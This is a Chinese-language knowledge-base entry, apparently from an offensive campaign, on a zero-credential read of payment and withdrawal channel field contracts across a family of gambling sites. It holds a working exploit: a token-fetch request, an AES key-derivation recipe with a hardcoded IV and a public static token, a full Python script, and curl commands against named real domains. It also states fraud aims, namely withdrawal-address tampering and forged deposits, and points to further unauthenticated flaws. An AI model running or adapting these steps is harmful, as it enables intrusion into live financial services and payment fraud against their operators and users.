# getPayFieldOss 零账号读取全站支付/提现渠道字段契约

## 一、适用面与定位

同族博彩站群（Go 微服务后端，`/hall/api/*` 网关）的 lobby/finance 读接口。
`GET /hall/api/lobby/finance/getPayFieldOss?useType={100|200|300|400}` 在**零账号**状态下被 finance/backcenter 微服务受理，返回 `code:1` 真实业务文档，一次吐出全站支付/提现渠道的字段级 DTO 契约。

四档语义（各实例实测）：

| useType | 域 | 1386/1565 渠道数 | 2860 渠道数 | 30086 渠道数 | 典型 dbField |
|---|---|---|---|---|---|
| 100 | OnlineRecharge 在线充值 | 198 | 11 | 1 | payAccount / phone / pinNumber / realName / walletPsw |
| 200 | TransferReceivingAccount 转账收款 | 121 | 58 | 54 | account / accountType / bankBranch / bankCode / pinNumber / realName |
| 300 | TransferRecharge 转账充值 | 12 | 8 | 8 | payAccount / payRemark / realName |
| 400 | Withdrawal 提现 | 137 | 65 | 53 | account / accountType / bankBranch / bankCode / paymentQrCode / realName |

**★ 渠道数与字段集合逐站不同（2860 与 1386/1565 差异极大，30086 只有 116 渠道/152 字段，差近 5 倍），不要把 468 或 497 这个合计数当成本族常量。**
响应体带 `"version":"v2.12.0"`。

与 kb#571（siteCode 1932 的 `POST /hall/api/finance/certify/getUserWithdrawAccountRules`，117 组/146 字段）的关系：**同族不同读口**。那条只覆盖提现账户规则；本条覆盖充值/转账收款/转账充值/提现四域，并额外给出 `payWayId` 与 `wayUseTypeCode` 枚举真值。两条不重复，可互相印证。

## 二、前置条件

- 零账号零凭据。匿名静态 guest token 仅用于本地派生响应解密密钥，**不是身份凭据**。
  - 1386/1565 实例：把该 token 回填到 `token` 请求头亦可（等价）。
  - **2860 / 2530 / 30086 实例：`token` 头可整字段删除、无 Cookie、无会话，仍回 `code:1`**（见第十三、十四节）。
- 只打 api_domain 的 `/hall/api/*`（响应带 `x-env-*` 头）；主站前端域名多为 SPA 404/310B，是假阴性。
- python3 + requests + pycryptodome；直连（`requests.Session().trust_env = False` / `curl --noproxy '*'`），避免代理把响应改写。js.pk177.win 对平台代理常 TLS 握手失败，必须 `--noproxy '*'`。
- 每发间隔 ≥2s，四发即可，不需要扫。

## 三、请求与解密

### 0) 取匿名 token

```http
POST /hall/api/gohal/getSysInfo HTTP/1.1
Host: <api_domain>
content-type: application/json;charset=UTF-8
x-data-mode: plain
siteCode: <siteCode>
platformType: 5
currency: CNY
language: zh-CN
domain: <站点配置域>

{}
```

→ HTTP 200（1565 实例 8244B；1386 实例 8020B；30086 实例 8984B），`data.token = <匿名静态游客 token>`。

### 1) 解密配方（照抄）

```
key = md5(token + md5(token).hexdigest())[2:18]   # 16 字节 hex 字符串
IV  = "5421698523412578"
算法 = AES-128-CBC + ZeroPadding（先试 PKCS7 unpad，失败再 rstrip \x00）
密文 = 响应体裸 base64（无前缀、无换行）
```

要点：`x-data-mode: plain` 只控制**请求**编码；响应仍是密文，必须解密。key 派生用 token 原文，不是 md5 全串。

siteCode 2860 / 2530 / 30086 共用同一平台级静态 guest token（`b2e3d672-9d88-47a7-81b4-9d7ffc62054f` → k1 = `46233ef7d5e864a0`，可作自检对照）。该串是前端公开的匿名 token，不是用户凭据，换站仍需重新取本站 token 派生。

### 2) 读四域

```http
GET /hall/api/lobby/finance/getPayFieldOss?useType=400 HTTP/1.1
Host: <api_domain>
x-data-mode: plain
token: <上一步取到的匿名 token>   ← siteCode 2860/30086 实测可整字段删除
siteCode: <siteCode>
domain: <站点配置域>
platformType: 5
currency: CNY
language: zh-CN
```

→ HTTP 200 / 219820B 密文（1565）；2860 为 123052B；30086 为 87724B。
响应头：`X-Env-Backcenter-Biz-Finance: 0`、`x-env-go-biz-finance-center-internal: 0`（真进 finance 微服务）；2860/30086 并列 `x-env-backcenter-gateway-external: 0`。
解密后（155840B / 2860 为 99035B / 30086 为 60835B）：

```json
{"version":"v2.12.0","code":1,"time":1794237253,
 "data":{"1729382256910300700":{"wayUseTypeCode":"173",
          "fields":[{"inputNeed":1,"inputShowMsg":"请输入钱包地址","showName":"钱包地址",
                     "dbField":"account","regExpressions":"...","lengthMin":0,"lengthMax":...}]}}}
```

单条渠道 DTO 结构（提现域示例）：

```json
{"wayUseTypeCode":"1","fields":[
  {"fieldId":6341068275337658398,"fieldName":"银行卡号","dbField":"account",
   "regExpressions":"^\\d{1,50}$","lengthMin":1,"lengthMax":50,
   "inputNeed":1,"inputShowMsg":"请填写银行卡号","payWayId":7205759403792853625}]}
```

其余三域同理，只换 `useType`。

## 四、判据（四态分离，缺一不可）

| 态 | 请求 | 响应 | 判读 |
|---|---|---|---|
| a 漏洞本体 | `?useType=100/200/300/400` | 200 + 大文档，解密 `{"code":1,"data":{...}}` | **成立**：零账号受理并返回真实业务文档 |
| b 空档位（已挂载） | 2860 的 `?useType=500/700/0` | 200 / 172B，解密 `{"code":1,"msg":"success","data":{},"version":"v2.12.0"}` | **已挂载但该档无渠道**，不是未挂载 |
| c 路由基线 | 同前缀随机 action（如 `qaRndAct9x2z`） | 404 / 9B `Not Found`（1565、2860）或 404 / 172B base64 加密错误信封（1386、30086） | 排除网关通配；各实例 404 形态不同，各自以本实例基线为准 |
| d 服务级证据 | 任意档 | 响应头 `X-Env-Backcenter-Biz-Finance: 0`（1386/1565 另有 `x-env-go-biz-finance-center-internal: 0`；2860/30086 为 `x-env-backcenter-gateway-external: 0`） | 真达微服务 handler，而非边缘层 |

**值域错配档逐站不同**：1386 传 19 位渠道 ID 当 useType → 200 / 172B `{"code":119990010,"msg":"method argument type mismatch"}`；**2860 的 500/700/0 走空集合路径而非 119990010**，判据以本实例基线为准，不要照抄。

重复性：换独立会话、重新取 token 复打同档，`code:1` 与字节数稳定（排除缓存/偶发）；换第二个 api_domain 域名（同后端）复打 getSysInfo 得同一 `x-env-go-biz-gohal-server: 0`，证明不是单主机偶发。

## 五、敏感字段样例（提现域「银行卡号」权威真值）

| useTypeId | fieldId | fieldName | dbField | regExpressions | lengthMin/Max | payWayId | wayUseTypeCode |
|---|---|---|---|---|---|---|---|
| 1729382256910300553 | 6341068275337658398 | 银行卡号 | account | `^\d{1,50}$` | 1/50 | 7205759403792853625 | 1 |
| 1441151880758649084 | — | 银行卡号 | account | `^\d{12,16}$` | — | — | — |
| 4899916394579220005 | — | 银行卡号 | account | `^\d{8,19}$` | — | — | — |
| 6341068275337748735 | — | 银行卡号 | account | `^\d{8,19}$` | — | — | — |
| 5188146770730931751 | — | 银行卡号 | account | `^\d{9,10}$` | — | — | — |
| 8358680908399730946 | — | 银行卡号 | account | `^\d{9,10}$` | — | — | — |
| 1441151880758708976 | — | 银行卡号 | account | `^\d{9}$` | — | — | — |

其它代表性 dbField/regExpressions（siteCode 1386 实例）：

```
{"fieldName":"发卡银行","dbField":"bankCode","regExpressions":"^\\w{2,50}$"}
{"fieldName":"开户行地区","dbField":"bankBranch","regExpressions":"."}
{"fieldName":"BAKONG账号","dbField":"account","regExpressions":"^\\d{9,10}$"}
{"fieldName":"数字货币地址","dbField":"account","regExpressions":"^0:[a-zA-Z0-9-_:]{48,98}|^[a-zA-Z0-9-_:]{48,100}$"}
{"fieldName":"数字货币地址","dbField":"account","regExpressions":"^0x[a-fA-F0-9]{40}$"}
```

每条含 fieldId / fieldName / dbField / regExpressions / lengthMin / lengthMax / inputNeed / inputShowMsg / payWayId。

用途：直接按 `dbField` + `regExpressions` 构造绑卡/提现 DTO，省掉前端逆向与键名试错。实测佐证：同期 `payBindCard` 的「请填写银行卡号」字段级门在 17 种键名 × 3 种结构下全部零梯度，正是靠本接口解出的 `dbField=account` 才定案「阻塞点不在键名」。

## 六、失败时的常见原因（按概率排序）

1. **打错域名**：用主站前端域名请求 `/hall/api/*` → SPA 404/310B，误判「接口不存在」。必须用 api_domain（从 /cocos/config_data.json 解出，或已知的同后端域名），并且是**域名直连**，不需要 Host 头伪造（Host 伪造属另一条路径，见 kb#1105）。
2. **key 派生错**：必须 `md5(token + md5(token).hexdigest())[2:18]`；用 `md5(token)` 或完整 hexdigest 都解不开。
3. **解密 padding 用错**：只做 PKCS7 会在 ZeroPadding 响应上抛异常；应 PKCS7 → rstrip(`\x00`) 依次尝试，并校验解出文本以 `{`/`[` 开头。
4. **★ json.loads 抛 "Extra data"**：明文尾部有 29~115 字节填充残渣（siteCode 1386 实测 `'P'*80` / `'l'*108` / `'s'*115` / `0x1d*29`），必须用 `json.JSONDecoder().raw_decode()` 只取首个 JSON 对象；直接 `json.loads()` 会被误判成「解密失败」。
5. **useType 传成渠道 ID**：1386 回 `119990010`「method argument type mismatch」；2860 的 500/700/0 回 `data:{}` 空集合。两者都不是鉴权结论，是值域/档位问题。
6. **缺头**：`siteCode` / `domain` / `platformType` / `currency` / `language` 缺一会落到别的站点配置或直接报参数错误。
7. **token 头处理不当**：2860/2530/30086 可整字段删除；部分同族站填随机假值会被 410099 拦（表现为非 `x-env-*` 错误体）。不确定时两种都试一次。
8. **把 262144B 当异常**：useType=100 密文恰好 262144B（256KiB），明文仍完整可解；若某次 JSON 截断，重打一次即可，不要按半截文档统计渠道数。
9. **把 200/172B 当未挂载**：那是「已挂载但该档无渠道」，与 404/9B 严格分离。
10. **币种错**：站点头 `currency` 必须是该站启用币种（30086 用 USDT；CNY 站用 CNY）。传已关闭币种回 `41000`「币种已关闭」，会被误读成鉴权失败。

## 七、证伪条件

1. 删去 token 头复打 `useType=400` 不再回 `code:1` + `fields` 数组，而回落小字节错误体 / 403 → 「零凭据受理」结论失效（2860/30086 已反向实测 code:1）。
2. `useType=100/200/400` 返回同一份 data（长度/渠道数相同）→ 「值域分档」结论作废（2860 实测 24408/108888/123052、30086 实测 1536/90624/87724 三档各异，反向）。
3. 解出 JSON 不含 `dbField` / `regExpressions` → 「字段契约泄露」不成立（实测每字段都有，反向）。
4. 同前缀随机 action 也返 200 且可解密 → 「逐 action 差异化挂载」结论失效（已用 404/9B 与 404/172B 对照排除）。

## 八、影响与边界（如实声明，不放大）

- **① 认证/鉴权前置门缺失**：无任何账号会话即被 finance/backcenter 微服务受理并返回 `code:1` 真实业务文档；2860/2530/30086 连 token 头都不需要。
- **② 敏感设计信息全量泄露**：`dbField`（数据库字段名，直指后端表结构语义）、`regExpressions`（服务端正则，暴露可接受值域）、`lengthMin/Max`、`inputNeed`（必填性）、错误文案（可构造字段级 oracle）、`payWayId` 与 `wayUseTypeCode`（渠道类型枚举真值）、图标 OSS 路径模板。
- **③ 可组合性**：为绑卡/提现/人工入金 DTO 构造提供权威字典，直接降低后续资金链验证的猜测成本；提现域 `dbField=account` 即收款地址提交槽位，是「收款地址篡改」类验证的字段映射来源。
- **④ 边界**：返回的是渠道**配置契约**，不含任何用户个人数据、卡号、余额、订单、商户号或密钥；未取得会话/权限，未做任何写操作。故定 **medium** 而非 high。
- **⑤ 同面阴性**：`/hall/api/lobby/finance/*` 内不存在订单列表/凭证上传/审核/确认/置付/人工入账写叶（25 个候选 GET+POST 全 404/9B），详见 kb#27493。伪造入金不要把预算投在这个命名空间。

## 九、可复现脚本（改 BASE/SITE/DOMAIN 即可换站）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# getPayFieldOss 零账号读取渠道字段契约
# 依赖: pip install pycryptodome requests
# 用法: python3 hall_getpayfieldoss.py [api_domain] [siteCode] [domain] [currency]
import sys, json, time, base64, hashlib
import requests
from Crypto.Cipher import AES

BASE   = (sys.argv[1] if len(sys.argv) > 1 else "https://<api_domain>").rstrip("/")
SITE   = sys.argv[2] if len(sys.argv) > 2 else "<siteCode>"
DOMAIN = sys.argv[3] if len(sys.argv) > 3 else "<站点配置域>"
CURR   = sys.argv[4] if len(sys.argv) > 4 else "CNY"   # 资金盘多为 USDT
IV = b"5421698523412578"

def derive(token: str) -> bytes:
    return hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def dec(token: str, blob: str):
    try:
        raw = base64.b64decode(blob)
    except Exception:
        return None
    if not raw or len(raw) % 16:
        return None
    pt = AES.new(derive(token), AES.MODE_CBC, IV).decrypt(raw)
    cands = []
    p = pt[-1]
    if 1 <= p <= 16 and pt.endswith(bytes([p]) * p):   # PKCS7
        cands.append(pt[:-p])
    cands.append(pt.rstrip(b"\x00"))                    # ZeroPadding
    for c in cands:
        s = c.decode("utf-8", "replace").strip()
        if s[:1] in "{[":
            try:
                # ★ 关键：尾部有 29~115 字节填充残渣，必须 raw_decode 只取首个对象
                return json.JSONDecoder().raw_decode(s)[0]
            except Exception:
                continue
    return None

S = requests.Session()
S.trust_env = False   # 直连，不走环境代理

# 0) 匿名取站点静态 guest token（仅用于派生密钥，不是身份）
H0 = {"content-type": "application/json;charset=UTF-8", "x-data-mode": "plain",
      "siteCode": SITE, "platformType": "5", "currency": CURR,
      "language": "zh-CN", "domain": DOMAIN}
r = S.post(BASE + "/hall/api/gohal/getSysInfo", headers=H0, data="{}", timeout=25, verify=False)
TOKEN = r.json()["data"]["token"]
print("[token]", TOKEN, "resp_len", len(r.content))

H = {"x-data-mode": "plain", "token": TOKEN, "siteCode": SITE, "domain": DOMAIN,
     "platformType": "5", "currency": CURR, "language": "zh-CN"}
# siteCode 2860/2530/30086 实测：把上面 H 里的 "token" 键整条删掉仍回 code:1（fail-open）。

def call(use_type, headers=None):
    r = S.get(BASE + "/hall/api/lobby/finance/getPayFieldOss",
              params={"useType": use_type}, headers=headers or H, timeout=60, verify=False)
    env = {k: v for k, v in r.headers.items() if k.lower().startswith("x-env")}
    return r.status_code, len(r.content), env, dec(TOKEN, r.text.strip())

# 1) 路由基线 + 阳性档
r = S.get(BASE + "/hall/api/lobby/finance/qaRndAct9x2z", headers=H, timeout=25, verify=False)
print("[random-action]", r.status_code, len(r.content), r.text[:40])
# 2) 四域（含 token 整删的零凭据态）
H_NOTOKEN = {k: v for k, v in H.items() if k != "token"}
for ut in ("100", "200", "300", "400"):
    code, n, env, doc = call(ut, H_NOTOKEN)
    if isinstance(doc, dict) and doc.get("code") == 1:
        data = doc.get("data") or {}
        nch = len(data)
        nfd = sum(len(v.get("fields") or []) for v in data.values() if isinstance(v, dict))
        print(ut, code, n, env, "code=1 channels=", nch, "fields=", nfd)
    else:
        print(ut, code, n, env, "未命中:", str(doc)[:160])
    time.sleep(2.5)
```

预期输出（siteCode 1565）：
```
[token] <匿名 token> resp_len 8244
[baseline-channelId] (200, 172, {...finance...}, {'code': 119990010, 'msg': 'method argument type mismatch', 'data': None})
[random-action] 404 9 Not Found
100 200 262144 {...} code=1 channels= 198 fields= 199
200 200 195416 {...} code=1 channels= 121 fields= 149
300 200 21504  {...} code=1 channels= 12  fields= 16
400 200 219820 {...} code=1 channels= 137 fields= 170
```
预期输出（siteCode 1386，四档渠道/字段数完全相同，随机 action 为 404/172B 加密信封）。

预期输出（siteCode 2860，js.pk177.win，零 token 头）：
```
400 → 200 / 123052B → 99035B / 65 渠道（dbField 含 paymentQrCode）
200 → 200 / 108888B → 87719B / 58 渠道
100 → 200 /  24408B → 19631B / 11 渠道
300 → 200 / 8 渠道
500/700/0 → 200 / 172B → {"code":1,"data":{},"version":"v2.12.0"}
随机 action → 404 / 9B "Not Found" / 无 x-env-*
```

预期输出（siteCode 30086，USDT，零 token 头）：
```
100 → 200 /  1536B → 1 渠道 / 1 字段（付款人钱包地址 payAccount）
200 → 200 / 90624B → 54 渠道 / 71 字段
300 → 200 / 14848B → 8 渠道 / 11 字段
400 → 200 / 87724B → 53 渠道 / 69 字段
随机 action qaRndAct9x2z102 → 404 / 172B 密文错误信封，无 finance 的 x-env-*
```

## 十、证据落盘（复现时对照）

- siteCode 1565：`/root/artex/data/tasks/154/wdclose3/{p1_oss.py,p1_oss.json,p2_full.py,p2_full.json,oss_100.b64,…,oss_400.dec.txt,oss_summary.json}`
- siteCode 1386：`/root/artex/data/tasks/164/i53278/{probe_mount.sh,probe_finance.sh,decrypt_fin3.py,analyze_fin.py,out/*.hdr,out/*.body,out/*.dec.json}`
- siteCode 2860：`/root/artex/data/tasks/194/i76876/raw/{U100_payfield,U200_payfield,U400_payfield,U0_payfield,U500_payfield,U700_payfield,M1_miss_random_GET,...,R1_bankcard_POST,W1_getOrderList_GET,...,P8_notifyList}.{req,hdr,body}`（逐发可重放）
- siteCode 30086：`/opt/artex/data/tasks/1/i102/{raw_*.body, dec_*.json, contract_summary.json}`

## 十一、相关条目

- kb#27493 `hall-lobby-finance-no-deposit-write-leaves-25-candidates-404`（**本条的同批阴性面**：该命名空间 25 个置付/审核/凭证/人工入账候选 GET+POST 全 404/9B，非被墙）
- kb#571 `hall-api-sitecode1932-allhandler-zerocred-failopen-withdraw`（同族不同读口：`finance/certify/getUserWithdrawAccountRules`，146 字段提现规则表 + 全 handler fail-open 三态配方）
- kb#609 `hall-api-member-user-write-actions-zerocred-dto-fieldname-le`（同 siteCode 1565 的 member/user 写接口零凭据 DTO 层）
- kb#683 `hall-member-thirdpartylogin-zerocred-dto-fieldname-requester`（同 siteCode 1565 第三方登录/注册族）
- kb#713 `wg-finance-static-json-pig4cloud-default-key`（同族 finance 静态缓存 `payTypeV4/default.json`，pig4cloud 默认密钥）
- kb#1105 `wg-lobby-hall-api-网关-err_code-41009110-闸的唯一决定项是-host-头-真实-v`（同 siteCode 1386，Host 头伪造路径；本条是域名直连路径，互为补充）
- kb#27414 `paycenter-dragon-phoenix-hardcoded-signkey-real-order-persis`（siteCode 2860 真实充值建单面在 paycenter，不在 lobby/finance）
- kb#27892 `裸-ip-18090-静态对象面-sitecode-30086-零凭据-sign-key-s3-明文镜像`（**同 siteCode 30086** 的静态对象面：`/hall/api/finance/payTypeV4/default.json` 明文直出 sign_key，与本条动态 API 读口同站互补）

---

## 十二、实例记录（siteCode 1386，task#164 / finding_id=1185）

**前置纠偏（本实例的核心）**：先前对 146.103.79.17 / 157.185.143.95 的 `/hall` 挂载判型全部打在静态 OSS 桶（web-al-oss-1386.scf777.net）上，回来的是 310B SPA —— 属「打错 Host/域名」的假阴性（kb#571 记录的同型陷阱），与「网关不通」不是一回事。正解：先用 /cocos/config_data.json 解出 api_domain（kb#512），再**域名直连**。

### 挂载三态判型（4 发）

```bash
HDRS=(-H "siteCode: 1386" -H "currency: CNY" -H "x-data-mode: plain" -H "platformType: 5" \
      -H "token: b2e3d672-9d88-47a7-81b4-9d7ffc62054f" -H "Web-Version: v7.6.7" -H "language: zh-CN")

curl -sk --noproxy '*' --path-as-is -A "$UA" "${HDRS[@]}" \
  "https://objlnm.iubhc.com/hall/api/lobby/config/getAppDownloadInfo"
# → 200 / 3044B / {"version":"v2.12.0","msg":"success","code":1,...}
#   响应头：x-env-backcenter-biz-lobby: 0 / -domain: 0 / -ops: 0 / -upms: 0 / -gateway-external: 0
#           x-saas-server-id / x-trace-id / x-cache: Miss from cloudfront

curl -sk --noproxy '*' --path-as-is -A "$UA" "${HDRS[@]}" \
  "https://objlnm.iubhc.com/hall/api/gohal/getSysInfo?siteCode=1386&os_type=4"
# → 200 / 8020B / {"code":1,"msg":"返回成功","data":{"token":"b2e3d672-…",...}}
#   **x-env-go-biz-gohal-server: 0**（真进 Go handler）
#   data 内回吐的 token 就是前端静态公开的那个匿名 token 本身

curl -sk --noproxy '*' "https://qi3k96pc.gbhhdjsym071504.cc/hall/api/gohal/getSysInfo?siteCode=1386&os_type=4" …
# → 200 / 8018B / x-env-go-biz-gohal-server: 0 / server: gocache
```
⇒ 两个域名都是**可直接 DNS 解析访问的真实业务入口**，不需要 Host 头伪造（Host 伪造是 kb#1105 的另一条路径）。

### finance 四档

```
useType=100 → 200 / 262144B（256KiB 整）
useType=200 → 200 / 195416B
useType=300 → 200 /  21504B
useType=400 → 200 / 219820B
```
四发响应头均带 `X-Env-Backcenter-Biz-Finance: 0` + `x-env-go-biz-finance-center-internal: 0`；body 为纯 base64 文本。

### 解密与统计

k1 = md5("b2e3d672-9d88-47a7-81b4-9d7ffc62054f" + md5(该串).hexdigest())[2:18]；IV="5421698523412578"；AES-128-CBC；PKCS7 去填充；**raw_decode 只取首个 JSON**（尾部有 29~115 字节残渣）。

```
useType=100：渠道 198 / 字段 199，dbField={realName:193, walletPsw:5, payAccount:1}
             wayUseTypeCode 198 个（700~1259、6346、806673/806918/806990/806992）
useType=200：渠道 121 / 字段 149，dbField={account:127, realName:16, accountType:3, bankCode:2, bankBranch:1}
useType=300：渠道  12 / 字段  16，dbField={realName:9, payAccount:4, payRemark:3}
useType=400：渠道 137 / 字段 170，dbField={account:136, realName:22, paymentQrCode:7, bankCode:1, bankBranch:1, accountType:3}
>>> 合计 468 渠道 / 534 字段（与 siteCode 1565 逐档完全一致）
```

### 阴性对照

```
GET https://objlnm.iubhc.com/hall/api/lobby/finance/qaRndAct53278       → 404 / 172B / text/plain（base64 加密错误信封）
GET https://objlnm.iubhc.com/hall/api/lobby/finance/config/siteConfig    → 404 / 172B（该 action 在 siteCode=1386 未挂载）
```
⇒ 与 code:1 大文档在状态码与字节级双重分离，非统一拦截层；且必须用本站 token 派生密钥才解得出可读 JSON（错误密钥解出乱码），证明是服务端按本站 key 现场加密的业务文档。

---

## 十三、实例记录（siteCode 2860，task#194 / finding_id=1848）

**与 1386/1565 的关键差异：token 头可以整字段删除。** 本实例全程零凭据：`token` 头整字段删除、无 Cookie、无会话，仍回 `code:1` 全量渠道。匿名静态 guest token 只用于本地派生解密密钥，连提交都不需要。

```http
GET /hall/api/lobby/finance/getPayFieldOss?useType=400 HTTP/2
Host: js.pk177.win
siteCode: 2860
domain: pk177.win
platformType: 5
language: en
currency: PKR
x-version: 7.6.53
x-data-mode: json_cipher
Origin: https://pk177.win
Referer: https://pk177.win/
（无 token 头）
```
→ HTTP/2 200 / 123052B / `x-env-backcenter-biz-finance: 0` / `x-env-backcenter-gateway-external: 0`
body 为裸 base64；k1（由 staticToken `b2e3d672-9d88-47a7-81b4-9d7ffc62054f` 派生，k1=`46233ef7d5e864a0`）解密后 99035B：
`{"code":1,"msg":"success","version":"v2.12.0","data":{...65 个渠道...}}`

渠道元素样例：

```json
{"useTypeId":"1729382256910300602","wayUseTypeCode":"51","payWayId":"7205759403792853674","useType":400,"noWalletTag":0,
 "fields":[{"fieldName":"Wallet address","showName":"Wallet address","dbField":"account","inputType":0,"keyType":0,
            "regExpressions":"^((?!%|#|&|\\{|}|\\^|\\[|]|[\\u4e00-\\u9fa5]).){1,100}$","lengthMin":1,"lengthMax":100,
            "inputShowMsg":"Please enter wallet address","errorShowMsg":"Enter valid wallet address",
            "iconUrl":"{$WG_BUCKET_SITE$}/siteadmin/pay-icon/icon_wallet_wanpay.png"}]}
```

### 本实例四档（渠道数/dbField 集合与 1386/1565 完全不同，证明是逐站配置）

| useType | 密文 B | 明文 B | 渠道数 | dbField 集合 / 备注 |
|---|---|---|---|---|
| 100 | 24408 | 19631 | 11 | payAccount / phone / pinNumber / realName |
| 200 | 108888 | 87719 | 58 | account / accountType / bankCode / pinNumber / realName（showName 含 Bank Account / Issuing bank / BAKONG account / Huione account number） |
| 300 | — | — | 8 | wayUseTypeCode 704/764/834/999/1003/1008/1012/1207 |
| 400 | 123052 | 99035 | 65 | **新增 paymentQrCode**（"Bank card QR code" / "Payment QR"，人工入金收款二维码槽）+ account / bankCode / realName |

### ★ 第四态：「已挂载但该档无渠道」

`useType=500`（及 700、0）→ 200 / 172B，解密 = `{"code":1,"msg":"success","data":{},"version":"v2.12.0"}`。
这是 handler 正常执行、只是该档没有渠道。三态判型：

- 404 / 9B + 无 `x-env-*` → **未挂载**（如随机 action `qaRnd76876zz`）
- 200 / 172B + `x-env-*` + `data:{}` → **已挂载、该档空集合**
- 200 / 大字节 + `x-env-*` + `data:{...}` → **命中**

### 同批零凭据可读的其余只读叶（同一 backcenter 命名空间）

`getSiteGuaranteeRule` 200/10416B（站点保证金/担保规则）、`getPayChooseBank` 200、`getSiteCurrencyExchangeRateForOss?siteCode=2860&queryRateType=1` 200、`getBankCurrencyAutoMappingCardNoRule` 200、`getPayConfig` 200（GET/POST 均可，token 有无结果一致）。

### 敏感度边界（本实例逐字段核对）

只泄露字段契约：渠道归类、字段名、落库列名 `dbField`、服务端校验收款正则、长度上下限、图标 OSS 路径模板；**未含**任何真实商户号、密钥、账号值、订单号、余额（options 仅 2 个非空 value，均非敏感值）。故仍判 medium。

### 同面阴性

同前缀 25 个置付/审核/入账语义候选（auditDepositOrder / confirmDeposit / manualCredit / uploadVoucher / getManualOrderList 等）GET+POST 双发全 404/9B、无任何 `x-env-backcenter-*`，而同期同前缀只读叶 200 + x-env —— 判定该命名空间无这些写叶，属该面此路不通，不是被墙。详见 **kb#27493**。

### 环境坑

该域名（js.pk177.win）对平台代理 TLS 握手失败；必须 `curl -sk --noproxy '*' --http2` 直连，串行 ≥2.7s。

---

## 十四、实例记录（siteCode 30086，USDT 站，task#1 / finding_id=3，2026-11-17）

**差异点：token 头整字段删除亦回 code:1（与 2530/2860 同档）；但该站渠道规模是全族最小的一档（合计 116 渠道 / 152 字段），且提现域直接给出收款地址槽位映射。**

```http
GET /hall/api/lobby/finance/getPayFieldOss?useType=400 HTTP/2
Host: <api_domain>
x-data-mode: plain
siteCode: 30086
domain: <站点配置域>
platformType: 5
currency: USDT
language: zh-CN
（不发送 token 头）
```

→ 200 / 87724B / `x-env-backcenter-biz-finance: 0` / `x-env-go-biz-finance-center-internal: 0` / `x-env-backcenter-gateway-external: 0`；body 为裸 base64，按静态 guest token 派生 k1 后 AES-128-CBC 解出 `{"code":1,"version":"v2.12.0","data":{...53 渠道 / 69 字段...}}`。

### 本实例四档（零凭据、token 头整删）

| useType | 密文 B | 渠道数 | 字段数 | 备注 |
|---|---|---|---|---|
| 100 | 1536 | 1 | 1 | 单一「付款人钱包地址」payAccount |
| 200 | 90624 | 54 | 71 | 转账收款，account/accountType/bankCode/realName |
| 300 | 14848 | 8 | 11 | 转账充值 payAccount/payRemark |
| 400 | 87724 | 53 | 69 | 提现，dbField 含 account/realName/paymentQrCode/accountType |

### 提现收款地址即 `dbField=account`（字段映射，供收款地址篡改验证用）

```json
{"payWayId":"288230376151831830","wayUseTypeCode":"530","useType":400,
 "fields":[{"fieldName":"数字货币地址","dbField":"account",
            "regExpressions":"^(?:D|9|A)[1-9A-HJ-NP-Za-km-z]{33}$",
            "lengthMin":34,"lengthMax":34,"inputNeed":1,"inputShowMsg":"请输入数字货币地址"}]}
```

⇒ 提现收款地址是客户端提交的 `dbField=account`，服务端只按渠道 `regExpressions` 校验格式，**未在该读口暴露任何「地址与账号绑定」的白名单**。这条只提供字段映射，不等于越权本身；是否可改成他人地址需另做写侧验证。

### 阳性/阴性三重对照（本实例定向排除 WAF 伪 200）

| 态 | 请求 | 响应 | 判读 |
|---|---|---|---|
| A 阳性（带公开静态 token） | useType=400 | 200 / 87724B / 有全部 `x-env-*` | 解密 code:1，53 渠道 |
| B 零凭据 | useType=400，token 头整字段删除 | 200 / 87724B / 有全部 `x-env-*` | **解密 code:1，渠道 ID 集合与 A 完全一致** |
| C 假 token | useType=400，token=`<随机 GUID>` | 200 / 145B / **无任何 `x-env-*`** | `{"code":-1,"err_code":410099,"msg":"...logged out..."}` → 被拦 |
| D 未挂载基线 | 同前缀随机 action `qaRndAct9x2z102` | 404 / 172B 密文错误信封，仅 lobby/gateway 的 x-env | 无 finance 的 `x-env-*` → 该 action 未挂载 |

⇒ 分叉只由 token 头取值决定：填随机值被 410099 拦、整字段删除反而放行 ⇒ 网关只做 token 格式校验，鉴权前置门缺失，非通配放行也非 WAF 伪 200。裸 base64 只有用本站 guest token 派生的 k1 才解得出明文，进一步证明是服务端现场加密的真实业务文档。

### 同批同面附证 / 环境

- `payListV4` / `payListV5` / `payCategoryChannelList` / `payTypeV4` 同 token 有无均 200 且解密成功（同命名空间零凭据读面成片）。
- 币种必须 USDT：该站 `currency: CNY` 回 `41000`「币种已关闭」，不是鉴权失败。
- 必须直连：`requests trust_env=False` / `curl -sk --noproxy '*'`；串行 ≥2.5s。
- 证据落盘：`/opt/artex/data/tasks/1/i102/{raw_*.body, dec_*.json, contract_summary.json}`。